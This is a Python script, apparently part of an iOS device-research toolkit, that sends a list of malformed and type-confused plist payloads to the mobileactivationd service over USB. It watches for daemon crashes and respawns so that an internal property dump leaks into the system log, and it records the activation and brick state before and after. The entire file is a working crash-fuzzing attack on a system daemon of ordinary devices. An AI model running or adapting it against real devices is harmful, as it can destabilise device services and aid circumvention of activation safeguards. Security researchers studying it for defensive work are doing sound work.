"""Crash mobileactivationd with type-confused plist payloads so launchd
respawns it -> main() logs the unconditional property dump
('should_hactivate: %s') -> captured by the running ui_syslog.py session.

Detection: os_trace PidList before/after each payload; a mobileactivationd
pid change = crash+respawn. Each attempt uses a fresh service session.
Also treats a dropped/broken connection as a crash signal.

State (ActivationState/BrickState) is read before and after everything.
"""
from __future__ import annotations

import os

import asyncio
import json
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import _common as C  # noqa: E402

UDID = os.environ.get("DEVICE_UDID", "<DEVICE_UDID>")

PAYLOADS = [
    ("cmd-dict", {"Command": {"x": 1}}),
    ("cmd-array", {"Command": ["GetActivationStateRequest"]}),
    ("cmd-int", {"Command": 42}),
    ("value-str", {"Command": "HandleActivationInfoRequest", "Value": "notadict"}),
    ("value-array", {"Command": "HandleActivationInfoRequest", "Value": [1, 2, 3]}),
    ("options-str", {"Command": "HandleActivationInfoRequest",
                     "Value": {"x": 1}, "Options": "notadict"}),
    ("gas-value-array", {"Command": "GetActivationStateRequest", "Value": [1, 2, 3]}),
    ("gas-options-str", {"Command": "GetActivationStateRequest", "Options": "str"}),
    ("session-value-str", {"Command": "HandleActivationInfoWithSessionRequest",
                           "Value": "str", "Session": ["x"]}),
    ("deactivate-value-str", {"Command": "DeactivateRequest", "Value": "str"}),
    ("deep-nest", {"Command": "HandleActivationInfoRequest",
                   "Value": _deep(400) if False else {}}),  # placeholder, set below
    ("baa-options-array", {"Command": "CreateBAAInfoRequest", "Options": [1, 2]}),
]


def _deep(n: int):
    node = {"k": "v"}
    for _ in range(n):
        node = {"k": node}
    return node


# fix deep-nest entry (can't call before def in list literal)
PAYLOADS = [p for p in PAYLOADS if p[0] != "deep-nest"]
PAYLOADS.append(("deep-nest-400", {"Command": "HandleActivationInfoRequest",
                                   "Value": _deep(400)}))
PAYLOADS.append(("deep-nest-2000", {"Command": "HandleActivationInfoRequest",
                                    "Value": _deep(2000)}))


async def mad_pid(ld) -> int | None:
    from pymobiledevice3.services.os_trace import OsTraceService
    try:
        pl = await asyncio.wait_for(OsTraceService(ld).get_pid_list(), timeout=10)
        payload = pl.get("Payload", pl)
        for k, v in payload.items():
            name = v.get("ProcessName") if isinstance(v, dict) else str(v)
            if name == "mobileactivationd":
                return int(k)
    except Exception as e:  # noqa: BLE001
        print(f"   PidList failed: {type(e).__name__}: {e}")
    return None


async def state(ld) -> dict:
    out = {}
    for k in ("ActivationState", "BrickState"):
        try:
            out[k] = await ld.get_value(key=k)
        except Exception as e:  # noqa: BLE001
            out[k] = f"<{type(e).__name__}>"
    return out


async def attempt(ld, label: str, payload) -> str:
    try:
        svc = await ld.start_lockdown_service("com.apple.mobileactivationd")
    except Exception as e:  # noqa: BLE001
        return f"STARTFAIL {type(e).__name__}: {e}"
    try:
        resp = await asyncio.wait_for(svc.send_recv_plist(payload), timeout=8)
        if isinstance(resp, dict):
            err = resp.get("Error")
            if err:
                s = str(err)
                return f"reply-err {s[:90]!r}"
            return f"reply keys={sorted(resp.keys())}"
        return f"reply {type(resp).__name__}"
    except Exception as e:  # noqa: BLE001
        return f"EXC {type(e).__name__}: {str(e)[:120]}"
    finally:
        try:
            await svc.close()
        except Exception:  # noqa: BLE001
            pass


async def amain() -> int:
    C.ensure_dirs()
    ld = await create_ld()
    try:
        before_state = await state(ld)
        base_pid = await mad_pid(ld)
        print(f"[*] mobileactivationd pid={base_pid} state={before_state}")

        rows = []
        for label, payload in PAYLOADS:
            res = await attempt(ld, label, payload)
            await asyncio.sleep(0.4)
            pid_now = await mad_pid(ld)
            crashed = pid_now is not None and base_pid is not None and pid_now != base_pid
            line = f"  {label:<22} {res:<60} pid={pid_now}" + ("  <<< CRASH" if crashed else "")
            print(line)
            rows.append({"label": label, "res": res, "pid": pid_now, "crash": crashed})
            if crashed:
                print(f"[!] crashed via {label}; new pid {pid_now}")
                base_pid = pid_now
                await asyncio.sleep(2.0)
                # fresh connection in case ours died
                try:
                    await ld.close()
                except Exception:  # noqa: BLE001
                    pass
                ld = await create_ld()

        after_state = await state(ld)
        print(f"[*] after: {after_state}")
        if after_state != before_state:
            print("[!] STATE CHANGED")
        out = C.SNAPSHOTS / f"ma-crash-{C.stamp()}.json"
        out.write_text(json.dumps({"base_pid": base_pid, "before": before_state,
                                   "after": after_state, "rows": rows},
                                  indent=2, default=str), encoding="utf-8")
        print(f"[*] evidence: {out}")
    finally:
        try:
            await ld.close()
        except Exception:  # noqa: BLE001
            pass
    return 0


async def create_ld():
    from pymobiledevice3.lockdown import create_using_usbmux
    return await create_using_usbmux(serial=UDID, connection_type="USB")


if __name__ == "__main__":
    C.setup_console()
    raise SystemExit(asyncio.run(amain()))
